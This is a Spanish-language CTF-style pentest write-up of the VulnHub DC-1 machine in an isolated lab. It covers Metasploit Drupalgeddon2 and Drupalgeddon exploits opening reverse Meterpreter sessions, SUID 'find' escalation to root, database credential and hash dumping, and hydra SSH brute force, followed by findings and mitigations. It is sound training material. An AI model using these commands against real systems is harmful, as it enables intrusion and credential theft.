# Pentest web — DC-1 (VulnHub)

🇪🇸 Español · [🇬🇧 English](README.en.md)

Después del [pentest de Metasploitable2](../01-pentest-metasploitable2) y del [laboratorio de Active Directory](../02-active-directory-lab), quería un reto distinto: una máquina **vulnerable por una aplicación web**, atacada a ciegas y de principio a fin. Elegí **DC-1**, de VulnHub, y me puse en la piel de un atacante externo que solo conoce la IP y tiene que descubrirlo todo hasta llegar a **root**. A diferencia del laboratorio de Active Directory, donde las vulnerabilidades las preparé yo, aquí no sabía qué fallos tenía la máquina: había que encontrarlos. Este trabajo forma parte de mi preparación para la **eJPTv2** y de mi portfolio.

> **Entorno controlado y autorizado.** DC-1 es una máquina de prácticas que corre en mi laboratorio, en una red solo-anfitrión aislada, sin acceso a internet ni a mi red de casa. Ninguna de estas técnicas debe emplearse contra sistemas ajenos.

> **Confidencialidad.** Al tratarse de una máquina pública de VulnHub, las credenciales y los hashes que aparecen son del propio reto, no datos reales de nadie. No se expone ninguna información personal mía; las direcciones IP son privadas del laboratorio.

> **Informe ejecutivo (PDF).** Este writeup es la versión técnica. El informe ejecutivo, con formato profesional, niveles de severidad y mitigaciones, está aquí: **[Informe-ejecutivo-DC-1.pdf](Informe-ejecutivo-DC-1.pdf)**.

---

## Índice

- [1. Alcance](#1-alcance)
- [2. Metodología](#2-metodología)
- [3. Entorno del laboratorio](#3-entorno-del-laboratorio)
- [4. Reconocimiento](#4-reconocimiento)
- [5. Enumeración web](#5-enumeración-web)
- [6. Vía de entrada A — Drupalgeddon2 (RCE)](#6-vía-de-entrada-a--drupalgeddon2-rce)
- [7. Escalada de privilegios — SUID en find](#7-escalada-de-privilegios--suid-en-find)
- [8. Post-explotación — base de datos y rastro de flags](#8-post-explotación--base-de-datos-y-rastro-de-flags)
- [9. Vía de entrada B — inyección SQL (Drupalgeddon)](#9-vía-de-entrada-b--inyección-sql-drupalgeddon)
- [10. Vía de entrada C — fuerza bruta a SSH](#10-vía-de-entrada-c--fuerza-bruta-a-ssh)
- [11. Resumen de hallazgos](#11-resumen-de-hallazgos)
- [12. Recomendaciones y mitigaciones](#12-recomendaciones-y-mitigaciones)
- [13. Conclusiones](#13-conclusiones)
- [14. Herramientas](#14-herramientas)

---

## 1. Alcance

- **Objetivo:** la máquina **DC-1** (VulnHub), vulnerable por diseño. IP `192.168.56.103`.
- **Atacante:** Kali Linux en la misma red solo-anfitrión (`192.168.56.102`).
- **Punto de partida:** caja negra total, **sin credenciales ni información previa**. Solo la IP.
- **Objetivo final:** entrar por los servicios expuestos y escalar hasta `root`.
- **Autorización:** laboratorio propio, aislado de internet.

## 2. Metodología

Seguí todas las fases de un ataque real, de principio a fin:

1. **Reconocimiento** — descubrir puertos y servicios.
2. **Enumeración web** — identificar la aplicación, su versión y sus rutas.
3. **Explotación** — aprovechar los fallos para conseguir una shell.
4. **Escalada de privilegios** — de usuario web a `root`.
5. **Post-explotación** — volcado de la base de datos y recogida del rastro de *flags*.
6. **Documentación** — hallazgos, impacto y mitigaciones.

Como la máquina resultó tener **varias vías de entrada**, las documento todas: no basta con el primer camino a root, un buen informe recoge todos los fallos que debe corregir el defensor.

## 3. Entorno del laboratorio

- **Virtualización:** VirtualBox.
- **Red:** solo-anfitrión aislada (`192.168.56.0/24`), sin salida a internet.
- **Máquinas:** Kali (atacante, `192.168.56.102`) y DC-1 (objetivo, `192.168.56.103`). Kali tiene además una segunda tarjeta en modo NAT, usada solo para consultar documentación; DC-1 queda completamente aislada.

## 4. Reconocimiento

Lo primero, un escaneo completo de puertos y servicios con nmap:

```bash
sudo nmap -p- -sCV -n 192.168.56.103
```

| Puerto | Servicio | Qué indica |
|---|---|---|
| 22 | SSH | Acceso remoto (posible vía de entrada si hay credenciales débiles) |
| 80 | HTTP | Servidor web → **superficie de ataque principal** |
| 111 | rpcbind | Mapeador de puertos RPC |
| 43860 | RPC (puerto dinámico) | Servicio asociado a rpcbind |

El script `http-robots` de nmap encontró además un `robots.txt` con varios directorios. El puerto 80 era, claramente, la vía más prometedora, así que empecé por ahí.

> Usé la opción **`-n`** (sin resolución DNS) porque en esta versión de nmap el escaneo abortaba con un fallo del resolutor; de paso, va más rápido.

## 5. Enumeración web

Enumeré el puerto 80 con `whatweb`, `nikto` y `gobuster`. El servidor era un **Apache 2.2.22 (Debian)** sirviendo un **Drupal**. Rutas como `/user`, `/xmlrpc.php`, `/filter/tips` y el fichero `LICENSE.txt` confirmaron el CMS.

```bash
gobuster dir -u http://192.168.56.103 -w /usr/share/wordlists/dirb/common.txt -s "200,301,302" -b ""
```

`gobuster` devolvió la estructura típica de Drupal (`/includes`, `/misc`, `/modules`, `/sites`, `/themes`, `/node`, `/user`…). No aportó rutas ocultas nuevas, pero confirmó la instalación. El dato clave lo dio el `CHANGELOG.txt`: era **Drupal 7**.

> Identificar el CMS y su versión fue el paso decisivo. El Drupal 7 instalado está por debajo de los dos umbrales parcheados —7.58 para Drupalgeddon2 y 7.32 para la inyección SQL—, lo que lo deja expuesto a dos fallos críticos, públicos y automatizados.

## 6. Vía de entrada A — Drupalgeddon2 (RCE)

Drupal 7 anterior a la 7.58 es vulnerable a **Drupalgeddon2 (CVE-2018-7600)**: no sanea ciertos parámetros enviados en formato de *array*, lo que permite **ejecutar comandos de forma remota y sin autenticación**. Lo lancé con Metasploit:

```
msf6 > use exploit/unix/webapp/drupal_drupalgeddon2
msf6 > set RHOSTS 192.168.56.103
msf6 > set LHOST 192.168.56.102
msf6 > run
```

En segundos se abrió una sesión Meterpreter. `getuid` confirmó que entraba como `www-data` (el usuario del servidor web) y `sysinfo` reveló un **Debian con kernel 3.2**:

![Sesión Meterpreter como www-data tras Drupalgeddon2, con la salida de getuid y sysinfo](img/drupalgeddon2-shell.png)

## 7. Escalada de privilegios — SUID en find

Ya dentro como `www-data`, busqué binarios con el bit **SUID** (se ejecutan con los permisos de su dueño, no con los míos):

```bash
find / -perm -4000 -type f 2>/dev/null
```

En la lista apareció **`/usr/bin/find`**. Como `find` permite ejecutar órdenes con `-exec`, y es propiedad de `root`, podía usarlo para abrir una shell con privilegios de root. El `/bin/sh` de la máquina rechazaba la opción `-p`, así que usé `/bin/bash`:

```bash
find . -exec /bin/bash -p \; -quit
id
# uid=33(www-data) gid=33(www-data) euid=0(root) groups=0(root),33(www-data)
```

![Shell de root obtenida a través del SUID de find: id muestra euid=0(root)](img/suid-find-root.png)

El `euid=0(root)` confirma la escalada. La flag interna de la máquina describía exactamente esta técnica (*"Special PERMS will help FIND the passwd…"*), lo que confirma que era la vía prevista. La *flag* final estaba en `/root/thefinalflag.txt`.

## 8. Post-explotación — base de datos y rastro de flags

El fichero de configuración de Drupal guarda las credenciales de la base de datos en texto plano:

```bash
cat /var/www/sites/default/settings.php   # dbuser / R0ck3t
```

Con esas credenciales entré en MySQL y volqué la tabla de usuarios. La base de datos solo escuchaba en local, así que este paso se hace desde dentro de la propia máquina:

```bash
mysql -u dbuser -pR0ck3t drupaldb -e "select uid,name,pass from users;"
```

Aparecieron las cuentas `admin` y `Fred` con sus correos y sus hashes de Drupal 7 (`$S$…`):

![Volcado de la tabla de usuarios de Drupal con los hashes de admin y Fred](img/db-dump-users.png)

Intenté romper los hashes con John y el diccionario rockyou:

```bash
john --format=Drupal7 --wordlist=/usr/share/wordlists/rockyou.txt hashes.txt
```

No cayeron en un tiempo razonable, y eso es un dato interesante: Drupal 7 usa un *hashing* fuerte (SHA-512 con sal y 32.768 iteraciones), lo que hace inviable el crackeo masivo por diccionario aunque se tengan los hashes. Es una buena práctica que conviene destacar.

**Rastro de flags.** DC-1 esconde cinco *flags* que van guiando la metodología: la flag1 en la portada de Drupal, la **flag2** en `settings.php` (*"la fuerza bruta no es la única forma de entrar… ¿qué puedes hacer con estas credenciales?"*), la **flag3** en la base de datos (*"Special PERMS will help FIND the passwd…"*), la **flag4** en `/home/flag4` (*"¿puedes usar el mismo método para llegar a root?"*) y la final en `/root`. Cada una apunta al siguiente paso del ataque.

## 9. Vía de entrada B — inyección SQL (Drupalgeddon)

El mismo Drupal 7 también es vulnerable al **Drupalgeddon original (CVE-2014-3704)**, una **inyección SQL pre-autenticación** en el formulario de login: la API de base de datos no construye bien las consultas preparadas y permite inyectar SQL con un *array* de claves manipuladas, sin estar autenticado. La demostré como **segunda vía de entrada**, independiente de la primera, con Metasploit:

```
msf6 > use exploit/multi/http/drupal_drupageddon
msf6 > set RHOSTS 192.168.56.103
msf6 > set LHOST 192.168.56.102
msf6 > run
```

De nuevo una sesión Meterpreter como `www-data`, esta vez a través de la inyección SQL:

![Segunda sesión Meterpreter obtenida mediante la inyección SQL de Drupalgeddon](img/sqli-drupageddon.png)

> Que la máquina sea explotable por **dos vulnerabilidades distintas** es importante para el informe: son dos riesgos independientes que el defensor debe corregir.

## 10. Vía de entrada C — fuerza bruta a SSH

El puerto 22 estaba abierto, así que probé una **tercera vía**, ajena a la web. Primero miré los usuarios reales del sistema en `/etc/passwd` (los usuarios web `admin` y `Fred` no son cuentas de Linux, así que no sirven para SSH). El usuario `flag4` sí es una cuenta del sistema, y resultó tener una contraseña débil que `hydra` encontró por fuerza bruta:

```bash
hydra -l flag4 -P /usr/share/wordlists/rockyou.txt -t 4 -f ssh://192.168.56.103
# [22][ssh] login: flag4   password: orange
ssh flag4@192.168.56.103
```

Una vez dentro por SSH como `flag4`, repetí la escalada por el SUID de `find` y volví a `root` (el prompt pasa a `bash-4.2#`), cerrando la cadena completa también por esta vía:

![Acceso por SSH como flag4 y escalada a root mediante el SUID de find](img/ssh-flag4-root.png)

## 11. Resumen de hallazgos

| Nº | Hallazgo | Resultado | Severidad |
|----|----------|-----------|-----------|
| 1 | Ejecución remota de código — Drupalgeddon2 (CVE-2018-7600) | Shell como www-data | Crítica |
| 2 | Inyección SQL — Drupalgeddon (CVE-2014-3704) | Shell como www-data | Crítica |
| 3 | Escalada a root por SUID en `find` | Root | Alta |
| 4 | Acceso SSH con contraseña débil (fuerza bruta) | Acceso como flag4 → root | Alta |
| 5 | Exposición de datos sensibles en la base de datos | Volcado de usuarios y hashes | Media |
| 6 | Servicios RPC innecesarios expuestos (rpcbind) | No explotable (hardening) | Baja |
| 7 | Hashing robusto de contraseñas en Drupal 7 | Resistió el crackeo | Informativa |

Lo revelador es que DC-1 se comprometía por **tres vías independientes** y, en todas, se acababa en `root`. El fallo de fondo es el mismo: un Drupal muy desactualizado, agravado por un permiso SUID mal puesto y una contraseña débil en SSH.

## 12. Recomendaciones y mitigaciones

- **Actualizar Drupal** a una versión con soporte: corrige de golpe Drupalgeddon2 y la inyección SQL.
- **Corregir los permisos SUID:** retirar el bit SUID de `find` (`chmod u-s /usr/bin/find`) y auditar el resto de binarios.
- **Reforzar las credenciales:** contraseñas robustas, SSH con autenticación por clave pública y `fail2ban` frente a la fuerza bruta.
- **Reducir la superficie de ataque:** deshabilitar `rpcbind` y los servicios que no se usen; filtrar por firewall.
- **Proteger la información:** permisos estrictos sobre `settings.php`, usuario de base de datos con privilegios mínimos y base de datos escuchando solo en local.

## 13. Conclusiones

DC-1 ha sido mi primer pentest web completo a ciegas, y me ha servido para practicar toda la cadena: reconocimiento, identificación del CMS, explotación, escalada y post-explotación. Las lecciones que me llevo:

- **Identificar la tecnología y su versión lo es casi todo.** En cuanto supe que era Drupal 7, el resto era saber qué fallos arrastra esa versión.
- **Un permiso mal puesto tira todo el castillo.** No hizo falta un exploit de kernel: un SUID en `find` convertía cualquier acceso en root.
- **Documentar todas las vías, no solo la primera.** Geddon2, SQLi y SSH eran tres puertas distintas; las tres importan en el informe.
- **A veces lo interesante es lo que NO cae:** que los hashes de Drupal aguantaran el diccionario es, en sí, un hallazgo positivo.

## 14. Herramientas

- **VirtualBox** — virtualización del laboratorio.
- **Kali Linux** — máquina de ataque.
- **nmap** — reconocimiento de puertos y servicios.
- **whatweb / nikto / gobuster** — enumeración web.
- **Metasploit Framework** — explotación (Drupalgeddon2 y Drupalgeddon).
- **hydra** — fuerza bruta de credenciales SSH.
- **John the Ripper** — intento de ruptura de los hashes de Drupal 7.

---

**Referencias:** [CVE-2018-7600](https://nvd.nist.gov/vuln/detail/CVE-2018-7600) (Drupalgeddon2) · [CVE-2014-3704](https://nvd.nist.gov/vuln/detail/CVE-2014-3704) (Drupalgeddon, inyección SQL) · Máquina: DC-1 (VulnHub).
